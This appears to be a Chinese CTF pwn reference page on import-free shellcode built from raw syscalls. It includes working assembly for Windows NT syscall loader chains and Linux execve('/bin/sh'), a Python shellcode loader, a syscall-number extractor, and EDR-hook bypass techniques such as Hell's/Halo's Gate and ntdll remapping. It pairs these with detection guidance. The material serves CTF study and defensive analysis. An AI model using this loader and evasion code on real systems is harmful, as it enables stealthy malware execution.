---
title: "CTF Pwn - 纯 Syscall Shellcode（无导入表）"
categories: ["pwn"]
topics:
  - "Windows x64 syscall 调用约定"
  - "NtAllocateVirtualMemory 参数布局"
  - "ntdll stub 运行时取号"
  - "无导入表位置无关 shellcode"
  - "Linux 纯 syscall execve 与 mprotect"
  - "阴影空间与 16 字节栈对齐"
signals:
  - "PE 导入表为空或只剩 LoadLibraryA/GetProcAddress 两项"
  - "代码页出现 0F 05 且不属于 ntdll/kernel32 映射"
  - "反汇编出现 mov r10, rcx 后紧跟 mov eax, imm32"
  - "内存存在 MEM_PRIVATE + PAGE_EXECUTE_* 区域且无 MZ 头"
  - "进程崩溃码 0xC0000005 且 RIP 落在 syscall 指令之后"
  - "Linux 二进制 ldd 显示 statically linked 且无 libc 符号"
  - "ETW-TI 记录 NtAllocateVirtualMemory 但栈顶帧不在任何模块内"
load_when: "样本导入表被裁到只剩极少数 API、内存里出现裸 syscall 指令，或需要在特定 Windows build 上重新核对调用号、验证 NT 参数布局与栈对齐时加载。"
---

# CTF Pwn - 纯 Syscall Shellcode（无导入表）

> **适用版本**：Windows 10 19041–19045 / Windows 11 22621–26100（x64、WoW64）；Ubuntu 22.04（kernel 5.15）/ 24.04（6.8）x86_64
> **最后更新**：2026-12-13
> **覆盖**：x64 syscall 调用约定与寄存器副作用、NT 原生 API 参数布局、按 build 取号、无导入表的位置无关写法、Linux 纯 syscall 原语、体积与可打印率权衡、检测侧证据
> **参考**：j00ru NT syscall 表、Microsoft Win32/PE 文档、MITRE ATT&CK T1055/T1027

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先判断"这是纯 syscall 载荷"还是"只是被裁剪的普通 shellcode"。判据按可信度从高到低排列，前三条任意命中两条基本可以定论。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| 导入表为空，或只剩 `LoadLibraryA` + `GetProcAddress` | 载荷自己解析 API，不依赖链接器 | 查 PEB 遍历与导出表解析特征，见 `pwn-shellcode-peb-walk.md` |
| 代码页出现 `0F 05` 且该页不属于 `ntdll`/`win32u` 映射 | 直接发 syscall，绕过 userland stub | dump 该页，反汇编取 `mov eax, imm32` 的立即数 |
| `mov r10, rcx` 紧邻 `syscall` 之前 | 作者按 NT 原生约定写，不是编译器产物 | 说明 4 参走 r10，核对第 4 参是否被正确赋值 |
| `mov eax, imm32` 后直接 `syscall`，中间无 call | 硬编码调用号 | 用 j00ru 表比对目标 build，号错会静默失败 |
| 系统 build 为 19045 / 22621 / 26100，或进程是 WoW64 | 决定 `Nt*` 号与能否走 64 位 `syscall` | 先 `reg query` 取 `CurrentBuild`，再决定硬编码还是运行时取号 |
| 崩溃码 `0xC0000005`，RIP 在 `syscall` 之后一字节 | 号错或参数指针非法，内核已返回 | 换 build 重取号；检查 BaseAddress 是否在用户态 |
| 进程是 WoW64（x86 进程跑在 x64 OS） | 可能走 Heaven's Gate 切 64 位段 | 查 `retf`/`0x33` 段选择子与 `gs:[0x60]` 访问 |
| 内存区域 `MEM_PRIVATE` + `PAGE_EXECUTE_READWRITE`，起始无 `MZ` | 匿名可执行内存，典型 loader 产物 | 记录基址/大小，抓 `NtProtectVirtualMemory` 调用序列 |
| ETW-TI 有 `Nt*` 事件但调用栈顶帧不在任何已加载模块内 | 未导出/未签名的调用者 | 打开 `Microsoft-Windows-Threat-Intelligence` 会话留存 |
| Linux 侧 `ldd` 显示 `not a dynamic executable`，`strings` 无 libc 符号 | 静态链接或纯 syscall 汇编 | `strace -f -e trace=execve,mprotect,mmap` 看调用来源 |
| `/proc/<pid>/maps` 出现 `rwxp` 匿名段 | 先 RW 写入再 `mprotect` 提权 | 抓 `mprotect` 参数与长度，见本文 1.5 |

三条补充判据：体积（纯 syscall 的 `execve` 载荷 25–30 字节，NT 四步链 180–260 字节）、字符串（无 `KERNEL32.dll` 明文）、重定位（无 `.reloc`，全部 RIP 相对或 `call/pop` 取址）。命中后不要急着跑，先确认目标 build 与架构——调用号错一位就从"执行成功"变成"进程秒崩"。

## 核心知识点

### 1.1 x64 syscall 的寄存器契约与不可逆副作用

`syscall` 指令（编码 `0F 05`）在 x64 上把调用号放 `eax`，参数按 NT 约定放 `rcx`、`rdx`、`r8`、`r9`，**第五个及以后压栈**；关键差异是第 4 个参数走 `r10` 而不是 `rcx`，所以 ntdll 的每个 stub 都以 `mov r10, rcx` 开头（字节 `4C 8B D1`）。

返回时 `rax` 是 `NTSTATUS`：`0` 为成功，负值（最高位为 1）为失败，常见 `0xC000000D`（`STATUS_INVALID_PARAMETER`）、`0xC0000005`（`STATUS_ACCESS_VIOLATION`）。判定用 `test eax, eax` + `js`，不要用 `cmp eax, 0`——NTSTATUS 的成功值不只有 0（如 `STATUS_PENDING` = `0x103`）。

最容易被忽略的是副作用：`syscall` 会把**返回地址写进 `rcx`、把 RFLAGS 写进 `r11`**。因此 `syscall` 之后 `rcx` 和 `r11` 一定是垃圾，任何"先 `mov rcx, rdx` 再 syscall 再复用 rcx"的写法都会拿到一个代码段地址。

```asm
; 最小骨架：进入时 RSP%16 == 8（被 call 进入）
BITS 64
_start:
    sub  rsp, 0x28            ; 0x20 阴影空间 + 8 字节对齐修正
    mov  r10, rcx             ; 仅示意 NT 约定；纯 syscall 时按需赋值
    mov  eax, 0x18            ; NtAllocateVirtualMemory（Win10 22H2）
    xor  r9d, r9d             ; ZeroBits
    mov  r8d, 0x3000          ; MEM_COMMIT|MEM_RESERVE
    lea  rdx, [rel base]      ; 实际是 &BaseAddress 的指针，需可写
    mov  rcx, -1              ; NtCurrentProcess()
    syscall
    test eax, eax
    js   fail                 ; NTSTATUS < 0 即失败
    ; 后续略
fail:
    int3
```

检测侧：`syscall` 指令本身不含模块归属信息，EDR 的判据是"执行 `0F 05` 的 RIP 是否落在 `ntdll`/`win32u` 的映射内"。落在 `MEM_PRIVATE` 页即高置信告警；ETW-TI 的 `Microsoft-Windows-Threat-Intelligence`（provider GUID `F4E1897C-BB5D-5668-F1D8-040F4D8DD344`）会把 `NtAllocateVirtualMemory` 的调用方 PID/栈记下来，栈顶帧为空模块时同样是强信号。

### 1.2 四个必备原语的参数布局

无导入表的 loader 只需要四个原语：分配、写入、改权限、起线程。参数个数是硬约束，少压一个栈参数会读到上一个函数的残留值。

| 原语（x64） | 参数（rcx/rdx/r8/r9 + 栈） | 关键常量 |
| --- | --- | --- |
| `NtAllocateVirtualMemory` | 进程句柄, `&BaseAddress`, `ZeroBits`, `&RegionSize`, `AllocationType`, `Protect` | `0x3000` = COMMIT+RESERVE；`0x04` = RW |
| `NtWriteVirtualMemory` | 进程句柄, 目标地址, 源缓冲, 长度, `&已写` | 目标页必须是 RW 或可写提交页 |
| `NtProtectVirtualMemory` | 进程句柄, `&地址`, `&长度`, `NewProtect`, `&OldProtect` | `0x20` = PAGE_EXECUTE_READ |
| `NtCreateThreadEx` | `&hThread`, `0x1FFFFF`, 进程, 入口, 参数, `0`, `0`, 栈, 栈, `0`, `&attr` | 共 11 参，后 4 个压栈 |

这两个细节决定成败：`BaseAddress` 与 `RegionSize` 都是**指针**而不是值，传值会得到 `0xC000000D`；`RegionSize` 会被内核向上取整到页边界（4 KiB），并非必须页对齐，但传 0 直接失败。`NtCreateThreadEx` 的 11 个参数意味着要额外预留 `0x30` 字节栈空间（4 个栈参数 32 字节 + 对齐 8），公式是 `sub rsp, 0x28 + 8*N_stack`，N_stack 取 0 时是 `0x28`。

```asm
; NtCreateThreadEx 前 7 参的寄存器映射，后 4 参压栈
    mov  rcx, rbx             ; &hThread
    mov  rdx, 0x1FFFFF        ; THREAD_ALL_ACCESS
    mov  r8,  -1              ; NtCurrentProcess
    mov  r9,  rdi             ; 入口（RX 页内偏移）
    and  rsp, -16             ; 16 字节对齐
    sub  rsp, 0x38            ; 0x30 栈参数 + 0x20 阴影 - 已对齐修正
    mov  qword [rsp+0x20], 0  ; 参数 5: 线程参数
    mov  qword [rsp+0x28], 0  ; 参数 6: CreateFlags
    mov  qword [rsp+0x30], 0  ; 参数 7: ZeroBits
    mov  eax, 0xC1            ; NtCreateThreadEx（Win10 22H2）
    syscall
```

### 1.3 调用号随 build 漂移：必须运行时取号

调用号不是接口契约，只是 `ntdll` 里 stub 的立即数。Windows 10 19041–19045 相对稳定，Windows 11 22000+ 因新增系统调用发生重排，跨大版本硬编码必然出事。

| 函数 | 19041–19045 实测值 | 备注 |
| --- | --- | --- |
| `NtClose` | `0x0F` | 释放句柄 |
| `NtAllocateVirtualMemory` | `0x18` | 分配 |
| `NtWriteVirtualMemory` | `0x3A` | 写入 |
| `NtProtectVirtualMemory` | `0x50` | 改权限 |
| `NtCreateThreadEx` | `0xC1` | 起线程；22H2 之后的个别 build 有偏移 |

表中的值只能当"起点"，落地前用下面 8 字节模式从本机 `ntdll` 读真值：`4C 8B D1`（`mov r10, rcx`）+ `B8`（`mov eax, imm32`）+ 4 字节立即数。若首字节是 `E9`/`FF 25`，说明 stub 被 userland hook 改写，此时需要从磁盘干净副本（`CreateFileMapping` + `MapViewOfFile` 映射 `C:\Windows\System32\ntdll.dll`，或用 `\\?\GLOBALROOT` 路径）读取，不能直接用内存里的字节。

```python
import ctypes, struct
k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.GetModuleHandleW.restype = ctypes.c_void_p
h = k32.GetModuleHandleW("ntdll.dll")
k32.GetProcAddress.restype = ctypes.c_void_p
k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]
addr = k32.GetProcAddress(h, b"NtAllocateVirtualMemory")
raw = ctypes.string_at(addr, 8)          # 读 stub 前 8 字节
if raw[0] == 0x4C and raw[3] == 0xB8:    # mov r10,rcx; mov eax,imm32
    print("syscall no = 0x%X" % struct.unpack("<I", raw[4:8])[0])
else:
    print("stub 被改写或是转发 stub: %s" % raw.hex())
```

Halo's Gate / Hell's Gate 一类技巧（读相邻导出函数、用 ±1/±2 推导被 hook 函数的号）在 CTF 里可用，但前提是相邻函数没一起被 hook；Windows Defender 与主流 EDR 会同时改写 `Nt*` 的一整段区域，推导结果常常偏 1–2。更稳的是磁盘重映射后取号，代价是引入一次 `CreateFileMapping` 调用。

检测侧：内存里出现对 `ntdll.dll` 的 `SEC_IMAGE` 二次映射（同一模块两个基址）是 hollowing/重映射的典型特征，`PE-sieve` 的 "replaced" 与 "unmapped" 两类结果会分别报；Sysmon 不记录 `NtAllocateVirtualMemory`，别指望事件 ID 8，该事件只对应 `CreateRemoteThread`。

### 1.4 位置无关、栈对齐与阴影空间

位置无关有三条路：`call/pop` 取址（`E8 00 00 00 00 5B`，6 字节）、RIP 相对 `lea`（`48 8D 05 xx xx xx xx`）、或把数据放在 `call` 之后的"内联数据"区。`fnstenv` 在 x64 上不可用（`FNSTENV` 在 64 位模式被移除），只在 32 位遗留代码里出现，看到就当老 shellcode 处理。

阴影空间（shadow space）经常被误解：直接发 `syscall` **不需要**它，内核在 `KiSystemCall64` 里切换到内核栈；需要它的场景是 shellcode 内部再 `call` 任何 Win32/ntdll 函数——被调函数会把 `rcx`/`rdx`/`r8`/`r9` 溢写到 `[rsp+0x8]`~`[rsp+0x20]`，不预留就会踩掉自己的返回地址。对齐同理：`call` 前 `rsp % 16 == 0`，被调函数入口 `rsp % 16 == 8`，违反时崩在 `movaps`/`movdqa` 上，报 `0xC0000005` 而 RIP 落在 `memcpy` 或 `RtlCopyMemory` 内部，极容易误判成"参数错"。

```asm
; 安全调用任意 Win32 函数的三行模板
    and  rsp, -16             ; 抹掉高位，保证 16 字节对齐
    sub  rsp, 0x28            ; 0x20 阴影 + 8 对齐
    call r12                  ; r12 存函数地址
    add  rsp, 0x28
```

另一个坑是栈本身：如果 shellcode 是被异常处理/`jmp` 劫持进入的，`rsp` 可能指向未提交页或 guard page，一 `push` 就是 `0xC00000FD`（`STATUS_STACK_OVERFLOW`）。这类情况下先 `mov rsp, <自建栈顶>` 切到 `VirtualAlloc` 分配的可写页，再执行上面的模板。

### 1.5 Linux 侧纯 syscall 原语与 W^X

x86_64 的号写在 `/usr/include/x86_64-linux-gnu/asm/unistd_64.h`：`read`=0、`write`=1、`mmap`=9、`mprotect`=10、`execve`=59、`openat`=257、`memfd_create`=319、`execveat`=322、`exit_group`=231。参数走 `rdi`/`rsi`/`rdx`/`r10`/`r8`/`r9`（第 4 参同样是 `r10`，不是 `rcx`），返回值在 `rax`，错误以 `-errno` 形式返回，判 `cmp rax, -4095; jae err`。

`al` 截断是压缩体积的常用手法：`mov al, 59`（2 字节）只有在 `rax` 高 56 位为 0 时才等价于 `mov eax, 59`；进入 shellcode 时 `rax` 通常是任意值，所以要么先 `xor eax, eax`，要么用 `push 59; pop rax`（3 字节，`6A 3B 58`，`push imm8` 会符号扩展到 64 位，对 0–127 的号安全）。三条路的字节数分别是 2、4、3，体积敏感时选 `push/pop`。

```asm
; execve("/bin/sh", NULL, NULL)，27 字节量级
BITS 64
_start:
    xor  edx, edx             ; envp = NULL
    xor  esi, esi             ; argv = NULL（真实利用里常传 [path,NULL]）
    mov  rbx, 0x68732f6e69622f ; 小端 "/bin/sh"
    push rbx
    push rsp
    pop  rdi
    push 59
    pop  rax
    syscall
```

W^X 只在强制策略下才拦人：Ubuntu 22.04/24.04 默认允许 `mprotect(PROT_READ|PROT_WRITE|PROT_EXEC)`，SELinux 的 `execmem`/`execstack` 布尔、grsecurity/PaX 的 `MPROTECT` 才会返回 `EACCES`。稳妥写法是两步：`mmap(PROT_READ|PROT_WRITE)` → 拷贝 → `mprotect(PROT_READ|PROT_EXEC)`，`mprotect` 的地址必须页对齐（否则 `EINVAL`），长度按页向上取整。

检测侧：`auditd` 规则 `-a always,exit -F arch=b64 -S mprotect -F a2&0x2 -F a2&0x4` 能抓到"同时带写与执行"的 `mprotect`；`/proc/<pid>/maps` 里 `rwxp` 匿名段、`/proc/<pid>/syscall` 的 `execve` 来源地址（非 `libc` 段即直接 syscall）、以及 `perf` 的 `sys_enter_execve` 都是可用证据。

### 1.6 体积、可打印率与"为什么这样写就被抓"

| 载荷形态 | 典型体积 | 可打印率 | 主要检测点 |
| --- | --- | --- | --- |
| 单 `execve` | 25–30 B | 低（`0F 05` 不可打印） | 栈/堆可执行、`rwx` 段 |
| NT 四步链（分配/写/改权限/起线程） | 180–260 B | 中（大量 0 字节） | `MEM_PRIVATE` 可执行页、无线程模块归属 |
| 带 PEB 解析的完整 loader | 350–600 B | 中 | 导出表遍历、`LoadLibrary` 字符串缺失 |
| 带网络 stager | 120–200 B（stage1） | 低 | 固定前导、`recv` 后立刻 `jmp` |

体积压缩的取舍很清楚：省字节的手段（`push/pop`、`xor` 复用、`lea` 相对寻址）都会让指令模式更"教科书"，YARA 规则常直接匹配 `4C 8B D1 B8 ?? ?? ?? ?? 0F 05` 这种 stub 复刻串；反过来，为躲字符串匹配而动态拼 `ntdll` 名字（`push 0x6C6C64` 逐段压栈）又会让栈上出现短生命周期明文，被内存扫描抓到。

"为什么被杀"要落到具体层：Defender 的静态层看导入表与熵，行为层看 `MEM_PRIVATE` + `PAGE_EXECUTE_READWRITE` + 线程起始地址三件套；EDR 的内核回调（`PsSetCreateThreadNotifyRoutine`）在 `NtCreateThreadEx` 返回前就能拿到 `StartAddress`，一比对模块区间就出告警；ETW-TI 则记录 `NtProtectVirtualMemory` 的 `NewProtect`，从 RW 跳 RX 的短窗口是重点规则。纯 syscall 只躲掉了 userland hook 这一层，躲不掉以上任意一层。

## 攻击链与解题流程

### Step 1 目标环境指纹

**目的**：确定 build 号、架构、是否 WoW64，以及 CFG/ACG/CIG 是否开启——它们决定 `NtCreateThreadEx` 的入口地址能否为非模块地址。

**命令**：

```powershell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v CurrentBuild
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v UBR
Get-CimInstance Win32_OperatingSystem | Select-Object OSArchitecture, Version, BuildNumber
Get-ProcessMitigation -System | Select-String -Pattern "CFG|ACG|CIG"
```

**失败分支**：`Get-ProcessMitigation` 报 `Access is denied` → 改读注册表 `HKLM\SYSTEM\CurrentControlSet\Control\Session Manager\Kernel` 下的 `MitigationOptions`；WMI 服务被禁（`Get-CimInstance` 超时）→ 用 `systeminfo` 或 `wmic os get buildnumber` 兜底。

### Step 2 运行时取号

**目的**：拿到本机 `ntdll` 里四个 `Nt*` 的真实 `eax` 值，并确认 stub 未被 hook。

**命令**：

```powershell
python -c "import ctypes,struct;k=ctypes.WinDLL('kernel32');k.GetModuleHandleW.restype=ctypes.c_void_p;h=k.GetModuleHandleW('ntdll.dll');k.GetProcAddress.restype=ctypes.c_void_p;k.GetProcAddress.argtypes=[ctypes.c_void_p,ctypes.c_char_p];a=k.GetProcAddress(h,b'NtProtectVirtualMemory');r=ctypes.string_at(a,8);print(r.hex(), hex(struct.unpack('<I',r[4:8])[0]) if r[0]==0x4c else 'HOOKED')"
```

**失败分支**：输出以 `e9` 开头或十六进制里出现 `ff25` → stub 被 inline hook，改从磁盘映射干净 `ntdll.dll` 再读；`AttributeError`/`None` → 函数名拼写或导出转发（`Nt*` 一般转发到 `ntdll` 本体，不会转发到 `win32u`，出现 `None` 说明取错了模块句柄）。

### Step 3 汇编出位置无关 blob

**目的**：把汇编变成可注入的扁平二进制，并检查是否残留绝对地址。

**命令**：

```bash
nasm -f bin -o sc.bin sc.asm          # 文件首行必须是 BITS 64
python3 - <<'PY'
d = open("sc.bin","rb").read()
print("size", len(d), "zero-bytes", d.count(0))
print("printable %.1f%%" % (100*sum(32<=b<127 for b in d)/len(d)))
PY
objdump -D -b binary -m i386:x86-64 -M intel sc.bin | head -40
```

**失败分支**：`error: instruction not supported in 16-bit mode` → 忘了 `BITS 64`；反汇编里出现 `movabs rax, 0x...` 形式的绝对地址 → 说明用了 `mov rax, imm64` 存指针，改成 `lea rax, [rel ...]`；`size` 远超预期 → 检查是否把数据段和代码段混在同一个 `-f bin` 输出里。

### Step 4 本地 loader 验证

**目的**：在不依赖 `CreateRemoteThread` 的情况下跑通四步链，确认号、参数、对齐三者都对。

**命令**：

```python
import ctypes
k = ctypes.windll.kernel32
sc = open("sc.bin", "rb").read()
addr = k.VirtualAlloc(None, len(sc), 0x3000, 0x04)      # COMMIT|RESERVE, RW
ctypes.memmove(addr, sc, len(sc))
old = ctypes.c_ulong(0)
k.VirtualProtect(addr, len(sc), 0x20, ctypes.byref(old))  # PAGE_EXECUTE_READ
th = k.CreateThread(None, 0, addr, None, 0, None)
k.WaitForSingleObject(th, 3000)
print("exit code", k.GetExitCodeThread(th))
```

**失败分支**：`exit code 3221225477`（`0xC0000005`）→ 号错或参数指针非法，回 Step 2 重取；`3221225485`（`0xC000000D`）→ 参数个数/类型错，重点查 `BaseAddress` 传值而非传址；线程立刻退出但无异常 → `NtCreateThreadEx` 的入口偏移算错（多加了 `IMAGE_OPTIONAL_HEADER` 的 `ImageBase`）。

### Step 5 检测侧复核

**目的**：确认这套写法在目标机上会留下哪些可采集证据，以及哪些证据是自己无法消除的。

**命令**：

```powershell
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 50 |
  Where-Object { $_.Id -in 8,10,25 } | Format-Table TimeCreated,Id,Message -Wrap
logman query -ets | Select-String "Threat-Intelligence"
```

**失败分支**：`No events were found that match the specified selection criteria` → Sysmon 未装或配置里没开 8/10，改用 `wpr -start GeneralProfile` + ETW-TI 会话；`Get-WinEvent` 报 `Access is denied` → 需要管理员，退而用 `wevtutil qe` 读安全日志中的 4688（进程创建，看不到内存行为）。

## 常见变体与绕过

1. **Heaven's Gate（WoW64 切换）**：32 位进程用 `retf` 跳到 `0x33` 段选择子进入 64 位模式，再执行 x64 的 `0F 05`。仅 WoW64 有效；Windows 11 24H2 仍允许，但 ETW 的 `Microsoft-Windows-WoW64` 会给 transition 记录，且 `IsWow64Process2` 可被审计侧直接查。
2. **Halo's Gate / Tartarus Gate**：stub 被 hook 时，从相邻已导出函数的号做 ±1/±2 推导。适用条件是 hook 只覆盖目标函数；Defender 成段改写时推导会偏，需回退磁盘重映射。
3. **磁盘 ntdll 重映射取号**：`CreateFileMappingW` + `MapViewOfFile` 映射 `ntdll.dll` 的 `SEC_IMAGE` 副本，从干净副本读立即数。代价是同一模块出现两个基址，`PE-sieve` 的 unhooked/replaced 检测对此敏感。
4. **重复 `syscall` 号混淆**：每次调用前用 `xor eax, <随机增量>` 现算号。绕过静态特征匹配，但对 ETW-TI 的调用方 IP 无影响，属于纯静态层规避。
5. **`int 0x2E`**：x86 时代的系统调用门，在 x64 原生进程里不再路由到 NT 分发器，仅在 WoW64 的 32 位侧可能有效；现代 build 上基本失效，别当主力。
6. **`sysenter`**：32 位快速系统调用，只在 32 位模式有效；x64 下 `SYSENTER` 会进兼容路径，参数布局与 `syscall` 不同，容易在 `rcx` 上踩坑。
7. **回调替代 `NtCreateThreadEx`**：完全不创建线程，用 `EnumWindows`/`CreateTimerQueueTimer` 承载执行（见 `pwn-shellcode-callback-execution.md`）。差异是执行在线程池或调用方线程上，栈帧里会出现 `TppWorkerThread`。
8. **不 hook `Nt*` 而 hook `Win32`**：部分 EDR 只挂 `kernel32!VirtualAlloc`。纯 syscall 能过这一层，但内核回调与 ETW-TI 不经过 userland，等于换了个检测面而非消除检测面。
9. **Linux `memfd_create` + `execveat`**：`319` 建匿名文件 → 写入 → `322` 带 `AT_EMPTY_PATH (0x1000)` 执行，全程不落盘。检测点是 `/proc/<pid>/exe` 指向 `/memfd:name (deleted)`，以及 `execveat` 的 `dirfd` 非 `AT_FDCWD`。
10. **Linux 栈上执行**：`mmap` RW → 写入 → `mprotect` RX，且把长度取整到页边界。直接 `mprotect` 栈会因 `MAP_GROWSDOWN` 与 `EACCES` 失败，是新手最常见的翻车点。

## 工具与脚本模板

- **nasm 2.16+**：汇编成扁平二进制，`-f bin` 配 `BITS 64`；检查 `-l lst` 输出的偏移。
- **objdump / ndisasm**：反汇编 blob，`-b binary -m i386:x86-64 -M intel`。
- **pwntools 4.11+**：`asm()`、`shellcraft.amd64`、`pwnlib.asm.disasm`，`context.arch='amd64'`。
- **j00ru syscall 表**：按 build 查 `Nt*` 号，`vexillium.org/syscalls/nt/64/`。
- **Process Hacker / System Informer**：看进程内存区的 `Type`/`Protection`，定位 `MEM_PRIVATE` 可执行页。
- **PE-bear / CFF Explorer**：确认导入表是否为空、有无 `MZ` 头。
- **x64dbg**：单步 `syscall`，观察 `rax` 的 `NTSTATUS` 与 `rsp` 对齐。
- **Sysmon 15+**：事件 8（`CreateRemoteThread`）、10（`ProcessAccess`）、25（`ProcessTampering`）。
- **PE-sieve**：`pe-sieve64.exe /pid <pid> /dm`，检出 `unmapped`/`replaced` 可执行区。
- **capa**：`capa -f sc.bin`，按 `0F 05` 与 NT 常量推断能力。
- **strace / gdb**：Linux 侧 `strace -f -e trace=execve,mprotect,mmap`；`gdb -ex "catch syscall execve"`。
- **auditctl**：`-a always,exit -F arch=b64 -S execve -k proc_exec`。

取号 + 生成 + 校验的一体化模板（Python，需在目标 Windows 上跑，输出可直接贴进汇编）：

```python
#!/usr/bin/env python3
# 用途：从本机 ntdll 读 4 个 Nt* 的 syscall 号，输出 nasm 可用的 equ 段
# 输入：无（读当前进程 ntdll.dll）
# 输出：stdout 的 .asm 片段 + 每个函数 stub 的 8 字节十六进制
import ctypes, struct, sys

TARGETS = [b"NtAllocateVirtualMemory", b"NtWriteVirtualMemory",
           b"NtProtectVirtualMemory", b"NtCreateThreadEx"]

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.GetModuleHandleW.restype = ctypes.c_void_p
k32.GetProcAddress.restype = ctypes.c_void_p
k32.GetProcAddress.argtypes = [ctypes.c_void_p, ctypes.c_char_p]

base = k32.GetModuleHandleW("ntdll.dll")
if not base:
    sys.exit("ntdll 未加载，非 Windows 环境？")

print("; 由 syscall-no-extract.py 生成，务必在目标 build 上重跑")
for name in TARGETS:
    addr = k32.GetProcAddress(base, name)
    if not addr:
        print("; %s 未找到" % name.decode())
        continue
    raw = ctypes.string_at(addr, 8)
    # 期望：4C 8B D1 B8 <imm32>，否则说明被 inline hook 或换了 stub 形态
    if raw[:3] != b"\x4c\x8b\xd1" or raw[3] != 0xB8:
        print("; %s stub 异常: %s" % (name.decode(), raw.hex()))
        continue
    num = struct.unpack("<I", raw[4:8])[0]
    print("%-28s equ 0x%02X    ; stub=%s" % (name.decode(), num, raw.hex()))
```

## 易错点与验证

| 易错点 | 现象 | 验证方法 |
| --- | --- | --- |
| 第 4 参放 `rcx` 而非 `r10` | 函数返回 `0xC000000D` 或读到错误指针 | 单步到 `syscall` 前，`r10` 必须等于第 4 个实参 |
| 硬编码别处的调用号 | 进程秒崩，RIP 在 `syscall` 后一字节 | 用本机取号脚本重跑，比对十六进制 |
| `BaseAddress`/`RegionSize` 传值 | `0xC000000D`，参数看起来"全对" | 断点看 `rdx` 是否为指向栈变量的指针 |
| 栈未对齐就 `call` | 崩在 `memcpy`/`RtlCopyMemory` 内的 `movaps` | `x64dbg` 里看 `rsp & 0xF`，调用前必须为 0 |
| 忘记阴影空间 | 返回地址被被调函数覆盖，栈回溯断裂 | `p/x $rsp` 与 `[rsp+0x28]` 是否仍等于返回地址 |
| `syscall` 后复用 `rcx` | 拿到一段代码地址，行为诡异 | 反汇编确认 `rcx` 在 syscall 后被重新赋值 |
| 忽略 `NTSTATUS` 负值 | 拿 `rax=-1` 当地址继续用 | 每个 `syscall` 后加 `test eax,eax; js` |
| Linux 未清 `rdx`（envp） | `execve` 返回 `EFAULT`，shell 不起 | `strace -e trace=execve` 看第三参是否为非法指针 |
| `mprotect` 地址未页对齐 | `EINVAL`，`errno=22` | `addr & 0xFFF` 必须为 0 |
| 可打印编码器破坏 `0F 05` | `SIGILL`，RIP 指向解码后偏移 | 解码后 `objdump` 校验前 8 字节 |

## 进阶方向

1. **内核侧号表**：从 `ntoskrnl.exe` 的 `KiServiceTable` 与 `SSDT` 反推全表号，写一个不依赖 `ntdll` 的号生成器；读 j00ru 的 `windows-syscalls` 仓库源码理解差异来源。
2. **ETW-TI 事件语义**：读 `Microsoft-Windows-Threat-Intelligence` 的 manifest，确认 `NtProtectVirtualMemory` 事件携带的调用方字段，这决定"纯 syscall 还能被什么抓到"。
3. **ARM64 与 macOS**：`svc #0`、号在 `x8`、系统调用号表在 `sys/syscall.h`；macOS 的 `syscall` 号带 `0x2000000` 类前缀，跨平台 loader 要分支。
4. **seccomp 下的纯 syscall**：`PTRACE_SECCOMP_GET_FILTER` 能 dump 过滤器，理解哪些号被禁；CTF 里常考"只给了 `read`/`write`/`openat` 的白名单"。
5. **WoW64 转换层**：24H2 重写了 WoW64 的 CPU 转换逻辑，Heaven's Gate 的可行性要用 `IsWow64Process2` + 实测重新确认，别再照抄 2019 年的文章。

## 参考来源

- [j00ru — Windows x64 NT syscall table](https://j00ru.vexillium.org/syscalls/nt/64/) （访问于 2026-12-13）
- [j00ru/windows-syscalls — syscall 表原始数据仓库](https://github.com/j00ru/windows-syscalls) （访问于 2026-12-13）
- [Microsoft — VirtualProtect 函数文档](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect) （访问于 2026-12-13）
- [Microsoft — PE 格式规范（导出表与节表偏移）](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format) （访问于 2026-12-13）
- [MITRE ATT&CK — T1055 Process Injection](https://attack.mitre.org/techniques/T1055/) （访问于 2026-12-13）
- [MITRE ATT&CK — T1027 Obfuscated Files or Information](https://attack.mitre.org/techniques/T1027/) （访问于 2026-12-13）
- [hasherezade/pe-sieve — 内存扫描器源码](https://github.com/hasherezade/pe-sieve) （访问于 2026-12-13）
- [Microsoft Sysinternals — Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
